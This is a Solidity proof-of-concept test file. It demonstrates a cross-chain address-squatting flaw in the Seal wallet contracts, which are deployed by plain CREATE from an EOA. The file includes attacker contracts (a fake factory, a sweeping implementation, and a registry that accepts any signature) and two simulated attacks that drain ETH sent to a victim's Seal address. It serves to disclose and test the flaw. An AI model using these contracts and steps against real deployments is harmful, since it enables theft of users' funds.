// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {SealFactory} from "../../src/seal/SealFactory.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";
import {Clones} from "@openzeppelin/contracts/proxy/Clones.sol";

/// PoC for "crosschain-seal-address-squat".
///
/// The registry and the factory are deployed with plain CREATE from an ECDSA deployer EOA, and the
/// factory deploys the Seal implementation with plain CREATE at its own nonce 1. So every Seal
/// address is fixed by (deployer EOA, nonce) alone, not by any bytecode. On another EVM chain where
/// that EOA has not used the nonce yet, whoever holds the deployer key (a quantum attacker who read
/// the public key off the mainnet deploy transactions, a thief, or the deployer itself) can put any
/// code at the mainnet factory address and from there at every mainnet Seal address.
///
/// The "other chain" is simulated by snapshotting before the mainnet deploy, reverting, and
/// switching chain id. Holding the deployer key is simulated with vm.prank(deployer).
///
/// Each test PASSES while the problem exists. Mainnet Seals and Boys are not touched.

/// Attacker code placed at the factory address on the other chain.
contract FakeFactory {
    address public immutable implementation;

    constructor() {
        implementation = address(new EvilImpl()); // factory nonce 1, same as `new Seal(...)` on mainnet
    }

    function squat(bytes32 salt) external returns (address) {
        return Clones.cloneDeterministic(implementation, salt);
    }
}

/// Attacker code behind every squatted "Seal".
contract EvilImpl {
    function sweep(address payable to) external {
        to.transfer(address(this).balance);
    }

    receive() external payable {}
}

/// Attacker registry placed at the registry address on the other chain: accepts any signature.
contract EvilRegistry {
    function verifierOf(uint8) external pure returns (address) {
        return address(0xdead);
    }

    function verify(uint8, bytes calldata, bytes calldata, bytes calldata) external pure returns (bool) {
        return true;
    }
}

contract CrossChainSealAddressSquatPoC is Base {
    address deployer = makeAddr("qb deployer EOA");
    address payable thief = payable(makeAddr("thief"));
    uint64 constant REGISTRY_NONCE = 7;
    uint64 constant FACTORY_NONCE = 8;

    struct Mainnet {
        address registry;
        address factory;
        address implementation;
        address seal;
        bytes32 salt;
    }

    /// Mainnet deploy the way the README orders it (registry, then factory) from the deployer EOA,
    /// then alice creates her Seal with a real (mock-Falcon) possession proof.
    function _deployMainnet() internal returns (Mainnet memory m) {
        vm.chainId(1);
        vm.setNonce(deployer, REGISTRY_NONCE);

        uint8[] memory algs = new uint8[](2);
        algs[0] = FALCON;
        algs[1] = SLH;
        address[] memory vs = new address[](2);
        vs[0] = address(falcon);
        vs[1] = address(slh);
        VerifierRegistry.KnownAnswer[] memory kats = new VerifierRegistry.KnownAnswer[](2);
        kats[0] = _kat(falcon);
        kats[1] = _kat(slh);

        vm.prank(deployer);
        VerifierRegistry reg = new VerifierRegistry(algs, vs, kats);
        vm.prank(deployer);
        SealFactory fac = new SealFactory(reg);
        assertEq(address(reg), vm.computeCreateAddress(deployer, REGISTRY_NONCE));
        assertEq(address(fac), vm.computeCreateAddress(deployer, FACTORY_NONCE));

        factory = fac; // so _sealFor uses this factory
        Seal s = _sealFor(alicePk, aliceBackupPk);
        assertTrue(fac.isSeal(address(s)));

        m.registry = address(reg);
        m.factory = address(fac);
        m.implementation = fac.implementation();
        m.seal = address(s);
        // Everything below is public on mainnet: keyHash and backupKeyHash are in SealCreated, and
        // the full Falcon public key is in createSeal's calldata.
        m.salt = keccak256(abi.encode(keccak256(alicePk), SLH, keccak256(aliceBackupPk)));
    }

    /// The claim as written: attacker bytecode at the factory, implementation and Seal addresses.
    function test_crossChain_sealAddressSquat() public {
        uint256 beforeMainnet = vm.snapshotState();
        Mainnet memory m = _deployMainnet();

        // ---- Base (8453): the deployer EOA has never used nonce 8 here.
        vm.revertToState(beforeMainnet);
        vm.chainId(8453);
        assertEq(m.factory.code.length, 0, "no factory on this chain");
        assertEq(m.seal.code.length, 0, "no Seal on this chain");

        // An L2 airdrop to Boy holders, or a bridge UI defaulting the recipient to "same address",
        // sends 5 ETH to alice's Seal address here.
        vm.deal(m.seal, 5 ether);

        // The deployer key's holder burns nonces up to 8 and deploys FakeFactory.
        vm.setNonce(deployer, FACTORY_NONCE);
        vm.prank(deployer);
        FakeFactory fake = new FakeFactory();
        assertEq(address(fake), m.factory, "same factory address");
        assertEq(fake.implementation(), m.implementation, "same implementation address");

        address squatted = fake.squat(m.salt);
        assertEq(squatted, m.seal, "attacker code at alice's mainnet Seal address");

        EvilImpl(payable(squatted)).sweep(thief);
        assertEq(thief.balance, 5 ether, "thief swept what was sent to alice's Seal address");
        assertEq(m.seal.balance, 0);
    }

    /// Variant: the attacker deploys the GENUINE SealFactory bytecode at the factory address, so the
    /// genuine Seal implementation sits at the implementation address and the Seal is initialized
    /// with alice's real keyHash. The attacker only swaps the registry (also deployer-EOA CREATE).
    /// This shows pinning the factory/Seal bytecode alone would not help: the whole trust chain
    /// (verifiers, registry, factory) has to be deployed without the deployer key deciding the code.
    function test_crossChain_genuineFactory_evilRegistry() public {
        uint256 beforeMainnet = vm.snapshotState();
        Mainnet memory m = _deployMainnet();

        vm.revertToState(beforeMainnet);
        vm.chainId(8453);
        vm.deal(m.seal, 5 ether);

        vm.setNonce(deployer, REGISTRY_NONCE);
        vm.prank(deployer);
        EvilRegistry evilReg = new EvilRegistry();
        assertEq(address(evilReg), m.registry, "same registry address");
        vm.prank(deployer);
        SealFactory realCode = new SealFactory(VerifierRegistry(address(evilReg)));
        assertEq(address(realCode), m.factory, "same factory address, genuine bytecode");
        assertEq(realCode.implementation(), m.implementation, "genuine Seal implementation, same address");

        // createSeal with alice's public Falcon key and a garbage "possession signature".
        Seal s = Seal(payable(realCode.createSeal(alicePk, SLH, keccak256(aliceBackupPk), hex"00")));
        assertEq(address(s), m.seal, "alice's mainnet Seal address");
        assertEq(s.keyHash(), keccak256(alicePk), "initialized with alice's real key");

        // Any signature passes through the evil registry.
        s.execute(_call(thief, 5 ether, ""), vm.getBlockTimestamp() + 1, 0, alicePk, hex"00");
        assertEq(thief.balance, 5 ether, "thief swept alice's Seal address with no Falcon signature");
    }
}
